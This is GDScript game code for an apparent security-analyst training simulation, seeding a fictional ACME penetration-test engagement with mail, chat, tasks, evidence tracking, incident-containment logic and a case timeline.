	var started := "09:" + "%02d" % (8 + seed % 46) + ":" + "%02d" % (seed % 60)
	return {
		"pid": pid,
		"name": String(p["name"]),
		"path": String(p.get("path", "")),
		"user": String(p.get("user", "SYSTEM")),
		"service": String(p.get("service", "")),
		"parent": int(p.get("parent", 0)),
		"parent_name": String(parent.get("name", "—")),
		"priority": String(p.get("priority", "Normal")),
		"kind": String(p.get("kind", "app")),
		"status": String(p.get("status", "Running")),
		"threads": 4 + seed % 42,
		"handles": 120 + seed % 1800,
		"started": started,
		"command": String(p.get("path", "")) + ("" if String(p.get("service", "")) == "" else " -service"),
		"protected": bool(p.get("protected", false)),
	}

func end_process_tree(pid: int) -> Array:
	var procs := sample_processes()
	var targets: Array = [pid]
	var grew := true
	while grew:
		grew = false
		for p in procs:
			var child_pid := int(p["pid"])
			if targets.has(child_pid):
				continue
			if targets.has(int(p.get("parent", 0))):
				targets.append(child_pid)
				grew = true
	var done: Array = []
	for target in targets:
		var result := end_process(int(target))
		if bool(result.get("ok", false)):
			done.append(result)
	return done

func process_count() -> int:
	return sample_processes().size()

var employees: Array = []
var announcements: Array = []
var mail: Array = []
var tasks: Array = []
var chat_channels: Dictionary = {}
var project: Dictionary = {}
var performance: Dictionary = {}

var _company_ready := false

var evidence: Array = []
var mission: Dictionary = {}
var objectives: Dictionary = {}
var reviewed_vulns: Dictionary = {}

const REPORT_EVIDENCE_TARGET := 10

var _mission_ready := false
var _evidence_seq := 0
var _report_submitted := false
var _report_bundle := ""
var _report_review: Dictionary = {}
var terminal_history: Array = []
var case_steps: Dictionary = {}

func _build_company() -> void:
	if _company_ready:
		return
	_company_ready = true
	employees = [
		{"name": "Priya Nair", "role": "Engagement Lead", "team": "Offensive Security", "email": "priya.nair@vanta.security", "status": "Online"},
		{"name": "Marcus Bell", "role": "Senior Penetration Tester", "team": "Offensive Security", "email": "marcus.bell@vanta.security", "status": "In a meeting"},
		{"name": "Dana Okafor", "role": "SOC Analyst", "team": "Security Operations", "email": "dana.okafor@vanta.security", "status": "Online"},
		{"name": "Yuki Tanaka", "role": "Threat Intelligence Analyst", "team": "Threat Intel", "email": "yuki.tanaka@vanta.security", "status": "Away"},
		{"name": "Owen Grant", "role": "Red Team Operator", "team": "Red Team", "email": "owen.grant@vanta.security", "status": "Offline"},
		{"name": "Lena Fischer", "role": "GRC Consultant", "team": "Governance", "email": "lena.fischer@vanta.security", "status": "Online"},
		{"name": "Tom Whitfield", "role": "IT Operations Lead", "team": "IT Operations", "email": "tom.whitfield@vanta.security", "status": "Online"},
		{"name": "Iris Chen", "role": "Platform Lead (ACME)", "team": "Client Engineering", "email": "iris.chen@acme.example", "status": "In a meeting"},
	]
	announcements = [
		{"title": "Q4 assessment backlog published", "author": "Priya Nair", "when": "Today 09:12", "body": "The Q4 client backlog is now visible in the portal. Confirm your assignments by Friday so resourcing can finalise the schedule."},
		{"title": "New EDR agent rollout complete", "author": "IT Operations", "when": "Yesterday 17:40", "body": "All analyst workstations now run VANTA Endpoint Sensor 4.2. Report false positives through the SOC channel rather than disabling the agent."},
		{"title": "Reminder: evidence handling policy", "author": "Compliance", "when": "Monday 11:05", "body": "Screenshots and logs collected during an engagement belong in the client folder under /Documents/Clients. Do not store client data on removable media."},
		{"title": "ACME build server added to scope", "author": "Priya Nair", "when": "Today 10:40", "body": "The ACME build server (acme-ci-01, 10.20.4.35) and the engineering wiki (acme-wiki-01, 10.20.4.36) are confirmed in scope. The VPN pool remains out of scope."},
		{"title": "Certificate renewal scheduled", "author": "IT Operations", "when": "Today 09:48", "body": "The ACME certificate renewal is booked for 2026-12-11 17:00. Keep the default-certificate finding in the report as a delivery risk until the change is confirmed."},
	]
	project = {
		"id": "VANTA-2026-0417",
		"client": "ACME Corporation",
		"title": "External Network Security Assessment",
		"difficulty": "Intermediate",
		"deadline": "2026-12-11 18:00",
		"scope": "Public-facing web applications and the external address ranges listed in appendix_a.txt.",
		"lead": "Priya Nair",
	}
	# An engagement pack overrides the framing fields only. The machine, its
	# lessons and the evidence rules stay identical in every pack.
	var pack := EngagementCatalog.pack(engagement_id)
	if not pack.is_empty():
		for field in ["id", "client", "title", "lead", "deadline", "scope", "brief"]:
			if pack.has(field):
				project[field] = String(pack[field])
	tasks = [
		{"id": "t1", "title": "Review target scope", "status": "Completed", "priority": "High", "due": "Dec 8", "detail": "Confirm what is authorised before touching anything. The signed scope of work is in the client folder.", "objectives": ["Read scope_of_work.txt", "Note the authorised testing window", "Confirm out-of-scope systems"]},
		{"id": "t2", "title": "Gather publicly available information", "status": "Completed", "priority": "Medium", "due": "Dec 8", "detail": "Collect domains, certificates and anything else that is publicly reachable before active testing.", "objectives": ["Enumerate ACME domains", "Record public infrastructure", "Save findings to the client folder"]},
		{"id": "t3", "title": "Perform network discovery", "status": "In progress", "priority": "High", "due": "Dec 9", "detail": "Map the external address space and record which services answer. Keep the scan rate conservative.", "objectives": ["Scan 10.20.4.0/24", "Record open ports", "Store the scan output as evidence"]},
		{"id": "t4", "title": "Analyze discovered services", "status": "Pending", "priority": "High", "due": "Dec 9", "detail": "Fingerprint the services found during discovery and flag anything that looks out of date or exposed.", "objectives": ["Identify versions", "Flag exposed admin interfaces", "Note default certificates"]},
		{"id": "t5", "title": "Investigate vulnerabilities", "status": "Pending", "priority": "Critical", "due": "Dec 10", "detail": "Validate suspected weaknesses in the lab before writing them up. Never test outside the agreed scope.", "objectives": ["Review default credentials", "Confirm impact", "Capture the filtered packet stream", "Correlate the Luminous Mantle case across four tools"]},
		{"id": "t6", "title": "Collect evidence", "status": "Pending", "priority": "Medium", "due": "Dec 10", "detail": "Every finding needs reproducible evidence stored with the engagement.", "objectives": ["Hash a collected artifact", "Filter the captured logs", "Export the evidence summary"]},
		{"id": "t7", "title": "Submit final report", "status": "Pending", "priority": "High", "due": "Dec 11", "detail": "Write the assessment report with an executive summary, findings and remediation guidance, then submit it to the lead.", "objectives": ["Write executive summary", "Document each finding", "Submit to Priya Nair"]},
	]
	# Due dates are spread at the end, after any pack override.
	mail = [
		{"id": "m1", "from": "Priya Nair", "address": "priya.nair@vanta.security", "subject": "ACME kickoff — scope and contacts", "when": "09:24", "unread": true, "body": "Hi Alex,\n\nThe ACME assessment is now assigned to you. The signed scope is attached and the client lead is copied.\n\nPlease confirm the testing window before you start any active scanning, and remember that 10.20.4.31 was flagged in the previous engagement — check it first, but only if it falls inside the agreed ranges.\n\nPriya", "attachments": [{"name": "scope_of_work.txt", "path": "/Documents/Clients/ACME/scope_of_work.txt"}]},
		{"id": "m2", "from": "Marcus Bell", "address": "marcus.bell@vanta.security", "subject": "Re: 10.20.4.31 admin panel", "when": "08:51", "unread": true, "body": "Saw your note about the Tomcat manager page. Last time we looked it still accepted the default password, which is exactly the kind of thing the client wants confirmed.\n\nDo not change anything, just document what you see and pull the request/response pair.\n\nMarcus", "attachments": []},
		{"id": "m3", "from": "Dana Okafor", "address": "dana.okafor@vanta.security", "subject": "Alert triage handover — night shift", "when": "07:05", "unread": false, "body": "Handing over four open alerts. Two are brute force attempts from 203.0.113.45 and one is a malware detection on WKS-ANALYST-07.\n\nThe fourth looks like a phishing URL in a finance mailbox. I have not clicked it and neither should you — analyse it in the sandbox instead.\n\nDana", "attachments": [{"name": "suspicious_activity.log", "path": "/Downloads/suspicious_activity.log"}]},
		{"id": "m4", "from": "IT Operations", "address": "it@vanta.security", "subject": "Your password expires in 7 days", "when": "Yesterday", "unread": false, "body": "Your VANTA account password expires in 7 days. Update it from the account settings page to avoid losing access to client engagements.", "attachments": []},
		{"id": "m5", "from": "Accounts Receivable", "address": "billing@acme-invoices.example", "subject": "Invoice #88213 overdue — immediate action required", "when": "Yesterday", "unread": true, "body": "Dear customer,\n\nOur records show invoice #88213 remains unpaid. To avoid service suspension, confirm your payment details at the portal below within 24 hours.\n\nhttp://acme-invoices.example/secure/pay\n\nAccounts Receivable", "attachments": []},
				{"id": "m6", "from": "Yuki Tanaka", "address": "yuki.tanaka@vanta.security", "subject": "Threat intel: Luminous Mantle IOCs", "when": "Monday", "unread": false, "body": "New indicators for the Luminous Mantle campaign: 185.220.101.45 and the domain update-checker.example. The campaign targets finance teams with invoice-themed lures, so the mail in your inbox is probably a sample of it.\n\nYuki", "attachments": []},
		{"id": "m9", "from": "Priya Nair", "address": "priya.nair@vanta.security", "subject": "ACME scope follow-up — build server and wiki added", "when": "10:39", "unread": true, "body": "Alex,\n\nTwo additions to the signed scope: acme-ci-01 (10.20.4.35) and acme-wiki-01 (10.20.4.36). Both are operated by ACME, so they are fair game inside the testing window.\n\nThe VPN pool (10.20.12.0/24) stays out of scope. The full address list is in appendix_a.txt in the client folder, and the scope change is in the announcements.\n\nPriya", "attachments": [{"name": "appendix_a.txt", "path": "/Documents/Clients/ACME/appendix_a.txt"}]},
		{"id": "m10", "from": "Marcus Bell", "address": "marcus.bell@vanta.security", "subject": "Re: Jenkins on acme-ci-01", "when": "10:42", "unread": true, "body": "The build box has no authentication at all — the config sets useSecurity to false and leaves the script console open. It deploys to acme-app-01 over SCP.\n\nDo not restart it or change the config. Open the console read-only, capture the headers and the script page, and note the deploy path for the write-up.\n\nMarcus", "attachments": []},
		{"id": "m11", "from": "Tom Whitfield", "address": "tom.whitfield@vanta.security", "subject": "Cert renewal booked for 11 Dec", "when": "09:50", "unread": false, "body": "The ACME certificate renewal is booked for 2026-12-11 at 17:00. Until it lands, keep the default-certificate finding in the report as a business risk rather than closing it early.\n\nTom\nIT Operations", "attachments": []},
		{"id": "m12", "from": "Dana Okafor", "address": "dana.okafor@vanta.security", "subject": "Invoice lure — do not sign in", "when": "11:05", "unread": true, "body": "The invoice mail in your inbox points at acme-invoices.example, which is not an ACME domain. It is the Luminous Mantle pattern we saw in the night-shift alerts.\n\nYou can look at the page in the Browser sandbox, but do not enter credentials or mark it as trusted. Flag the domain in your report notes.\n\nDana", "attachments": []},
	]
	chat_channels = {
		"acme-assessment": [
			{"from": "Priya Nair", "when": "09:26", "text": "Alex, the ACME scope is signed and in your inbox. Shout here if anything looks out of scope."},
			{"from": "Marcus Bell", "when": "09:31", "text": "If you hit the Tomcat manager, grab the response headers too. The client asked about version disclosure."},
			{"from": "You", "when": "09:33", "text": "Will do. Starting with the discovery output already in the client folder."},
		],
		"soc-general": [
			{"from": "Dana Okafor", "when": "07:12", "text": "Four alerts open from the night shift. Two brute force, one malware, one phishing URL."},
			{"from": "Yuki Tanaka", "when": "07:40", "text": "The phishing URL matches the Luminous Mantle lure pattern. Do not browse it from an enrolled host."},
		],
		"random": [
			{"from": "Owen Grant", "when": "Monday", "text": "Whoever keeps booking the lab for 6am, I owe you a coffee and an apology for the angry ticket."},
			{"from": "Tom Whitfield", "when": "Yesterday", "text": "If the Jenkins box falls over again I am renaming it to acme-ci-02 and pretending it was always like that."},
		],
		"engagement-review": [
			{"from": "Priya Nair", "when": "10:41", "text": "Scope update is in your inbox and the announcements. Build server and wiki are in, VPN pool is out."},
			{"from": "You", "when": "10:44", "text": "Read it. The Jenkins console has no auth at all, and the FTP share still takes anonymous writes."},
			{"from": "Marcus Bell", "when": "10:47", "text": "Both are good findings. Keep them inside the window and write them up with the request and response."},
			{"from": "Priya Nair", "when": "10:52", "text": "And remember the invoice domain in your inbox is not ACME. Do not sign in to it from the workstation."},
		],
	}
	performance = {
		"rating": "4.6 / 5.0",
		"completed": 12,
		"on_time": 96,
		"reviews": "Q3 review: exceeds expectations",
		"streak": "5 assessments delivered without a scope violation",
	}
	# A pack's scenario file wins over the seeded defaults above. Sending mail
	# and moving tasks edit these arrays at runtime, so scenario() hands out a
	# deep copy rather than the cached file.
	var scenario := EngagementCatalog.scenario(engagement_id)
	if scenario.has("employees"):
		employees = scenario["employees"]
	if scenario.has("announcements"):
		announcements = scenario["announcements"]
	if scenario.has("tasks"):
		tasks = scenario["tasks"]
	if scenario.has("mail"):
		mail = scenario["mail"]
	if scenario.has("chat"):
		chat_channels = scenario["chat"]
	if scenario.has("performance"):
		performance = scenario["performance"]
	_spread_task_dates()

func _spread_task_dates() -> void:
	# Seeded variation moves the schedule, not the work: the same engagement run
	# on a different seed spreads its due dates differently.
	if engagement_seed == 0:
		return
	var offset := absi(engagement_seed) % 3
	for i in range(tasks.size()):
		var task: Dictionary = tasks[i]
		task["due"] = "Dec %d" % (7 + offset + (i >> 1))

func _ready_company() -> void:
	_build_company()

func _build_mission() -> void:
	if _mission_ready:
		return
	_mission_ready = true
	_build_company()
	mission = {
		"id": String(project["id"]),
		"client": String(project["client"]),
		"title": String(project["title"]),
		"lead": String(project["lead"]),
		"deadline": String(project["deadline"]),
		"brief": String(project.get("brief", "Deliver the ACME external assessment end to end. Every objective is backed by evidence collected with the workstation tools, then assembled into the final report.")),
	}
	objectives = {}
	for t in tasks:
		var tid := String(t["id"])
		var list: Array = t["objectives"]
		for i in range(list.size()):
			objectives["%s:%d" % [tid, i]] = {
				"task": tid,
				"index": i,
				"text": String(list[i]),
				"done": false,
				"when": "",
				"source": "",
			}
	_seed_mission()

func _seed_mission() -> void:
	# An incident pack opens on a live queue, not on a finished assessment: its
	# objectives are earned by containment, so seeded pentest evidence would
	# hand the player work they never did.
	if is_incident():
		return
	# A report pack can bring the evidence it opens with, so a fintech day does
	# not start by naming ACME. Without the list the assessment seed is used.
	var seeded: Array = pack_value("seed_evidence", [])
	if not seeded.is_empty():
		for raw in seeded:
			var row: Array = raw
			if row.size() >= 7:
				_record(String(row[0]), int(row[1]), String(row[2]), String(row[3]), String(row[4]), String(row[5]), String(row[6]))
		return
	_record("t1", 0, "file", "scope_of_work.txt", "Signed scope and testing window read from the client folder.", "File Explorer", "Dec 8 09:31")
	_record("t1", 1, "log", "Testing window", "Window 2026-12-08 09:00 to 2026-12-11 18:00 noted before active testing.", "Assessment notes", "Dec 8 09:34")
	_record("t1", 2, "notes", "Out-of-scope systems", "Third-party hosting, denial of service and social engineering confirmed out of scope.", "Assessment notes", "Dec 8 09:36")
	_record("t2", 0, "notes", "ACME domains", "acme.example, acme-app-01, acme-cert-01 and acme-db-01 enumerated.", "OSINT", "Dec 8 10:12")
	_record("t2", 1, "log", "Public infrastructure", "External address ranges recorded from public records.", "OSINT", "Dec 8 10:40")
	_record("t2", 2, "file", "observations.md", "First findings written to /Documents/Clients/ACME/observations.md.", "File Explorer", "Dec 8 11:02")
	_record("t3", 0, "file", "network_scan.txt", "Subnet 10.20.4.0/24 discovered in the previous pass.", "Client folder", "Dec 9 14:22")
	_record("t3", 1, "log", "Open services", "Open ports recorded for the ACME delivery hosts.", "Client folder", "Dec 9 14:24")

func task_by_id(id: String) -> Dictionary:
	_build_company()
	for t in tasks:
		if String(t["id"]) == id:
			return t
	return {}

func _objective_order(a: Dictionary, b: Dictionary) -> bool:
	return int(a["index"]) < int(b["index"])

func objectives_for(task_id: String) -> Array:
	_build_mission()
	var out: Array = []
	for key in objectives.keys():
		var o: Dictionary = objectives[key]
		if String(o["task"]) == task_id:
			out.append(o)
	out.sort_custom(_objective_order)
	return out

func objective_done(task_id: String, index: int) -> bool:
	_build_mission()
	var key := "%s:%d" % [task_id, index]
	if not objectives.has(key):
		return false
	return bool(objectives[key]["done"])

func objective_progress(task_id: String) -> Dictionary:
	_build_mission()
	var total := 0
	var done := 0
	for o in objectives_for(task_id):
		total += 1
		if bool(o["done"]):
			done += 1
	return {"done": done, "total": total}

func missing_objectives(task_id: String) -> int:
	var p := objective_progress(task_id)
	return int(p["total"]) - int(p["done"])

func can_complete(task_id: String) -> bool:
	var p := objective_progress(task_id)
	return int(p["total"]) > 0 and int(p["done"]) == int(p["total"])

func mission_counts() -> Dictionary:
	_build_mission()
	var total := objectives.size()
	var done := 0
	for key in objectives.keys():
		if bool(objectives[key]["done"]):
			done += 1
	return {"total": total, "done": done, "evidence": evidence.size()}

func mission_progress() -> float:
	var counts := mission_counts()
	if int(counts["total"]) == 0:
		return 0.0
	return float(int(counts["done"])) / float(int(counts["total"]))

func mission_complete() -> bool:
	_build_mission()
	# An incident pack is won by containment, so the queue, the host and the
	# persistence must agree before the last task can close.
	if is_incident() and not incident_contained():
		return false
	for t in tasks:
		if String(t["status"]) != "Completed":
			return false
	return true

func engagement_won() -> bool:
	return _report_submitted or mission_complete()

# --- Incident packs ------------------------------------------------------
# A pack with `victory: "incident"` closes on containment instead of a report.
# Its scenario names the beacon host, the persistence task and one objective
# per containment step, so the same state actions teach either job.
func pack_victory() -> String:
	return EngagementCatalog.victory(engagement_id)

func is_incident() -> bool:
	return pack_victory() == "incident"

func incident_plan() -> Dictionary:
	return pack_value("incident", {})

func scheduled_task_enabled(id: String) -> bool:
	_build_schedule()
	for raw in scheduled_tasks:
		var task: Dictionary = raw
		if String(task["id"]) == id:
			return bool(task["enabled"])
	return false

func open_alert_count() -> int:
	_build_cyber()
	var count := 0
	for a in alerts:
		var status := String(a["status"])
		if status == "New" or status == "Investigating":
			count += 1
	return count

func incident_contained() -> bool:
	if not is_incident():
		return false
	if open_alert_count() > 0:
		return false
	var plan := incident_plan()
	var host := String(plan.get("beacon_host", "")).to_lower()
	if host == "" or not is_host_isolated(host):
		return false
	var persistence := String(plan.get("persistence_task", ""))
	if persistence != "" and scheduled_task_enabled(persistence):
		return false
	# A ransomware pack is not contained while the share is still unreadable.
	if not pack_value("ransomware", {}).is_empty() and not encrypted_paths.is_empty():
		return false
	return true

func incident_step_title(step: String) -> String:
	match step:
		"alert":
			return "Alert queue read"
		"triage":
			return "Alert triaged"
		"block":
			return "Attacker address blocked"
		"isolate":
			return "Host isolated from the network"
		"persistence":
			return "Beacon persistence removed"
		"case":
			return "Indicators correlated across four tools"
		"handover":
			return "Incident handover recorded"
		"restore":
			return "Share restored from backup"
	return step

# The pack decides which objective each containment step completes. A step
# with no objective in the pack is ignored, so a report pack is unaffected.
func _incident_step(step: String) -> void:
	if not is_incident():
		return
	_build_mission()
	var plan: Dictionary = incident_plan().get("steps", {})
	if not plan.has(step):
		return
	var slot: Array = plan[step]
	if slot.size() < 2:
		return
	var task_id := String(slot[0])
	var index := int(slot[1])
	var key := "%s:%d" % [task_id, index]
	if not objectives.has(key) or bool(objectives[key]["done"]):
		return
	_record(task_id, index, "log", incident_step_title(step), "The " + incident_step_title(step).to_lower() + " during the " + case_title() + " incident.", "SOC Sentinel", "just now")
	evidence_changed.emit()
	career_changed.emit()
	if step == "handover":
		performance["completed"] = int(performance.get("completed", 0)) + 1
		career["delivered"] = int(career.get("delivered", 0)) + 1
		career_reviews.insert(0, {"date": "just now", "title": "Incident contained · " + String(mission.get("id", "")), "detail": "Closed the " + case_title() + " incident on containment with " + str(evidence.size()) + " pieces of evidence."})
		mail.append({"id": "m-incident-close", "from": String(mission.get("lead", "Dana Okafor")), "address": "dana.okafor@vanta.security", "subject": "Incident contained — thank you", "when": "now", "unread": true, "body": "Alex,\n\nThe queue is clear, the host is isolated and the persistence is gone. The containment log carries the timestamps, so I can hand it to the client as it stands.\n\nTake the rest of the shift, then I will line up the next engagement.\n\nDana", "attachments": []})
		notify("Incident contained. The engagement closes on the containment log.")
	else:
		_advance_incident()

# Containment is three separate facts, so the handover is written only once the
# queue, the host and the persistence all agree.
func _advance_incident() -> void:
	if not is_incident() or not incident_contained():
		return
	_incident_step("handover")

func evidence_for(task_id: String) -> Array:
	_build_mission()
	var out: Array = []
	for e in evidence:
		if String(e["task"]) == task_id:
			out.append(e)
	return out

func evidence_counts() -> Dictionary:
	_build_mission()
	var out := {"total": 0, "file": 0, "log": 0, "hash": 0, "finding": 0, "packet": 0, "notes": 0, "report": 0}
	for e in evidence:
		out["total"] = int(out["total"]) + 1
		var kind := String(e["kind"])
		if out.has(kind):
			out[kind] = int(out[kind]) + 1
	return out

func review_vuln(id: String) -> void:
	_build_mission()
	if reviewed_vulns.has(id):
		return
	reviewed_vulns[id] = true
	evidence_changed.emit()
	career_changed.emit()

func reviewed_count() -> int:
	_build_mission()
	return reviewed_vulns.size()

func _record(task_id: String, index: int, kind: String, title: String, detail: String, source: String, when: String) -> Dictionary:
	_evidence_seq += 1
	var key := kind + "|" + title + "|" + detail
	var duplicate := false
	for e in evidence:
		if String(e["key"]) == key:
			duplicate = true
			break
	var added := false
	if not duplicate:
		evidence.append({"id": "EV-%03d" % _evidence_seq, "key": key, "task": task_id, "index": index, "kind": kind, "title": title, "detail": detail, "source": source, "when": when})
		added = true
	var objective := false
	if index >= 0:
		var okey := "%s:%d" % [task_id, index]
		if objectives.has(okey):
			var o: Dictionary = objectives[okey]
			if not bool(o["done"]):
				o["done"] = true
				o["when"] = when
				o["source"] = source
				objective = true
			_sync_task(task_id)
			if objective:
				_check_incident_events("objective_done", {"task": task_id, "index": index})
	return {"added": added, "objective": objective, "duplicate": duplicate}

func _sync_task(task_id: String) -> void:
	var p := objective_progress(task_id)
	if int(p["total"]) == 0:
		return
	var t := task_by_id(task_id)
	if t.is_empty():
		return
	if int(p["done"]) == int(p["total"]):
		t["status"] = "Completed"
	elif int(p["done"]) > 0 and String(t["status"]) == "Pending":
		t["status"] = "In progress"

# --- Screen capture ------------------------------------------------------
# A capture is a real PNG on disk plus an evidence row, so the report can cite
# what the analyst saw instead of describing it from memory.
var screen_captures: Array = []

func capture_screen(node: Node, label: String = "") -> String:
	if node == null or not node.is_inside_tree():
		return "There is nothing to capture."
	var texture := node.get_viewport().get_texture()
	if texture == null:
		return "The screen could not be captured."
	var image: Image = texture.get_image()
	if image == null:
		return "The screen could not be captured."
	var dir := "user://captures"
	DirAccess.make_dir_recursive_absolute(dir)
	var seq := screen_captures.size() + 1
	var name := "capture_%02d.png" % seq
	var file := dir + "/" + name
	if image.save_png(file) != OK:
		return "The capture could not be written."
	var shown := ProjectSettings.globalize_path(file)
	screen_captures.append({"name": name, "file": shown, "when": sim_clock_text(), "label": label})
	collect_evidence("", -1, "capture", "Screen capture · " + (label if label != "" else sim_clock_text()), "Saved to " + shown, "Screenshot")
	return "Captured " + name + " into " + shown

func has_hash_evidence() -> bool:
	for raw in evidence:
		if String((raw as Dictionary).get("kind", "")) == "hash":
			return true
	return false

# A colleague pushes back when the report cites a finding nobody hashed, so
# evidence discipline is taught by the team instead of a tooltip.
func _nudge_for_hash() -> void:
	if bool(campaign.get("hash_nudge", false)) or has_hash_evidence():
		return
	campaign["hash_nudge"] = true
	var lines: Array = chat_channels.get("acme-assessment", [])
	lines.append({"from": "Priya Nair", "when": "now", "text": "Before I sign this off: I need the SHA-256 of the artefact you cite, not just the finding. Run it through the Hash Calculator and log the digest as evidence."})
	chat_channels["acme-assessment"] = lines
	chat_changed.emit("acme-assessment")
	push_notification("Priya Nair", "She wants the SHA-256 digest logged before she signs off.", "Team Chat")

func collect_evidence(task_id: String, index: int, kind: String, title: String, detail: String, source: String) -> Dictionary:
	_build_mission()
	var out := _record(task_id, index, kind, title, detail, source, "just now")
	if bool(out["added"]):
		var counts := mission_counts()
		notify("Evidence logged · " + title + " · " + str(int(counts["evidence"])) + " collected")
		evidence_changed.emit()
		career_changed.emit()
		if kind == "finding":
			_nudge_for_hash()
	return out

# --- The Luminous Mantle case -------------------------------------------
# One incident that only closes when four tools agree. Each tool records the
# step it can prove, and the fourth one writes the finding, so the objective
# cannot be ticked by opening a menu.
const CASE_STEPS := ["alert", "log", "packet", "hash"]
const CASE_INDICATORS := ["luminous", "185.220.101.45", "update-checker", "invoice"]

func case_data() -> Dictionary:
	var data: Dictionary = pack_value("case", {})
	return data

func case_indicators() -> Array:
	var data := case_data()
	var list: Array = data.get("indicators", CASE_INDICATORS)
	return list

func case_title() -> String:
	return String(case_data().get("title", "Luminous Mantle"))

func _case_indicator(text: String) -> bool:
	for marker in case_indicators():
		if text.contains(String(marker)):
			return true
	return false

func case_step_label(step: String) -> String:
	match step:
		"alert":
			return "Read the alert queue"
		"log":
			return "Filter the event log for the indicator"
		"packet":
			return "Find the callback in the packet capture"
		"hash":
			return "Hash the quarantined artefact"
	return step

func note_case_step(step: String) -> void:
	if not CASE_STEPS.has(step):
		return
	if bool(case_steps.get(step, false)):
		return
	case_steps[step] = true
	if case_complete():
		if is_incident():
			_incident_step("case")
		elif objectives.has("t5:3"):
			_record("t5", 3, "finding", case_title() + " case correlated", "The alert, the log line, the packet and the artefact hash all point at one indicator.", "SOC Sentinel", "just now")
		notify("Case closed: the " + case_title() + " indicators agree across four tools.")
		evidence_changed.emit()
		career_changed.emit()

func note_hash_checked(label: String) -> void:
	if _case_indicator(label.to_lower()):
		note_case_step("hash")

func case_progress() -> Dictionary:
	var done := 0
	for step in CASE_STEPS:
		if bool(case_steps.get(step, false)):
			done += 1
	return {"done": done, "total": CASE_STEPS.size(), "complete": done == CASE_STEPS.size()}

func case_complete() -> bool:
	return bool(case_progress()["complete"])

# --- Case File -----------------------------------------------------------
# The Case File reads the session; it does not keep a second machine. The
# timeline is assembled from the log, the queue, the evidence, the capture and
# the mailbox the tools already write, and a hypothesis is the only new state:
# an analyst's claim, with the evidence that supports it.
const HYPOTHESIS_STATES := ["Open", "Confirmed", "Rejected"]
var casefile_notes: Array = []
var _casefile_seq := 0

func case_overview() -> Dictionary:
	_build_mission()
	_build_cyber()
	var severity := "Low"
	var rank := {"Low": 0, "Medium": 1, "High": 2, "Critical": 3}
	for raw in alerts:
		var a: Dictionary = raw
		var level := String(a.get("severity", "Low"))
		if rank.has(level) and int(rank[level]) > int(rank[severity]):
			severity = level
	var status := "Open"
	if _report_submitted:
		status = "Delivered"
	elif case_complete():
		status = "Correlated"
	var host_rows: Array = []
	for raw in hosts:
		var h: Dictionary = raw
		if host_rows.size() >= 8:
			break
		host_rows.append({"name": String(h.get("hostname", "")), "ip": String(h.get("ip", "")), "role": String(h.get("role", ""))})
	var account_rows: Array = []
	for raw in accounts:
		var acc: Dictionary = raw
		if bool(acc.get("enabled", false)) and account_rows.size() < 8:
			account_rows.append(String(acc["name"]))
	return {
		"id": String(mission.get("id", "")),
		"client": String(project.get("client", "")),
		"title": case_title(),
		"analyst": session_user(),
		"severity": severity,
		"status": status,
		"scope": String(project.get("scope", "")),
		"brief": String(mission.get("brief", "")),
		"lead": String(mission.get("lead", "")),
		"deadline": String(mission.get("deadline", "")),
		"hosts": host_rows,
		"accounts": account_rows,
		"indicators": case_indicators().duplicate(),
	}

func _timeline_minutes(stamp: String) -> int:
	var marker := stamp.find(":")
	if marker < 2:
		return -1
	var hours := stamp.substr(marker - 2, 2)
	var minutes := stamp.substr(marker + 1, 2)
	if not hours.is_valid_int() or not minutes.is_valid_int():
		return -1
	return int(hours) * 60 + int(minutes)

func _timeline_row(when: String, source: String, title: String, detail: String, seq: int, order: int = -1) -> Dictionary:
	var rank := order
	if rank < 0:
		rank = _timeline_minutes(when)
	if rank < 0:
		rank = SHIFT_START_MIN + int(shift_minutes)
	return {"when": when, "source": source, "title": title, "detail": detail, "order": rank, "seq": seq}

func _timeline_before(a: Dictionary, b: Dictionary) -> bool:
	if int(a["order"]) == int(b["order"]):
		return int(a["seq"]) > int(b["seq"])
	return int(a["order"]) > int(b["order"])

# Newest first, so the most recent fact sits at the top of the view.
func case_timeline(source_filter: String = "All", limit: int = 120) -> Array:
	_build_mission()
	_build_cyber()
	var rows: Array = []
	var seq := 0
	if source_filter == "All" or source_filter == "Event log":
		for raw in event_log:
			var e: Dictionary = raw
			seq += 1
			rows.append(_timeline_row(String(e.get("time", "")), "Event log", String(e.get("source", "")) + " · " + str(int(e.get("event_id", 0))), String(e.get("message", "")) + " · " + String(e.get("computer", "")), seq))
	if source_filter == "All" or source_filter == "Alert":
		for raw in alerts:
			var a: Dictionary = raw
			seq += 1
			rows.append(_timeline_row(String(a.get("time", "")), "Alert", String(a.get("title", "")), String(a.get("severity", "")) + " · " + String(a.get("source", "")) + " → " + String(a.get("destination", "")) + " · " + String(a.get("status", "")), seq))
	if source_filter == "All" or source_filter == "Evidence":
		for raw in evidence:
			var ev: Dictionary = raw
			seq += 1
			rows.append(_timeline_row(String(ev.get("when", "")), "Evidence", String(ev.get("id", "")) + " · " + String(ev.get("title", "")), String(ev.get("source", "")) + " · " + String(ev.get("detail", "")), seq))
	if source_filter == "All" or source_filter == "Packet":
		for raw in packet_capture:
			var p: Dictionary = raw
			seq += 1
			var seconds := float(p.get("time", "0"))
			rows.append(_timeline_row(_traffic_clock(seconds), "Packet", String(p.get("protocol", "")) + " " + String(p.get("src", "")) + " → " + String(p.get("dst", "")), String(p.get("info", "")), seq, SHIFT_START_MIN + int(seconds / 60.0)))
	if source_filter == "All" or source_filter == "Mail":
		for raw in mail:
			var m: Dictionary = raw
			seq += 1
			rows.append(_timeline_row(String(m.get("when", "")), "Mail", String(m.get("subject", "")), "From " + String(m.get("from", "")) + " · " + String(m.get("address", "")), seq))
	rows.sort_custom(_timeline_before)
	if rows.size() > limit:
		rows = rows.slice(0, limit)
	return rows

func _traffic_clock(seconds: float) -> String:
	var total := SHIFT_START_MIN * 60 + int(seconds)
	var hour := (total / 3600) % 24
	var minute := (total / 60) % 60
	return "%02d:%02d" % [hour, minute]

func case_evidence_register() -> Array:
	_build_mission()
	var hashes: Array = []
	for raw in evidence:
		var e: Dictionary = raw
		if String(e.get("kind", "")) == "hash":
			hashes.append(String(e.get("title", "")).to_lower())
	var out: Array = []
	for raw in evidence:
		var row: Dictionary = raw
		var title := String(row.get("title", ""))
		var needle := title.to_lower()
		var integrity := "Unhashed"
		for raw_hash in hashes:
			var mark := String(raw_hash)
			if mark.length() >= 4 and (needle.contains(mark) or mark.contains(needle)):
				integrity = "Hashed"
				break
		out.append({
			"id": String(row.get("id", "")),
			"kind": String(row.get("kind", "")),
			"title": title,
			"detail": String(row.get("detail", "")),
			"source": String(row.get("source", "")),
			"when": String(row.get("when", "")),
			"task": String(row.get("task", "")),
			"case": String(mission.get("id", "")),
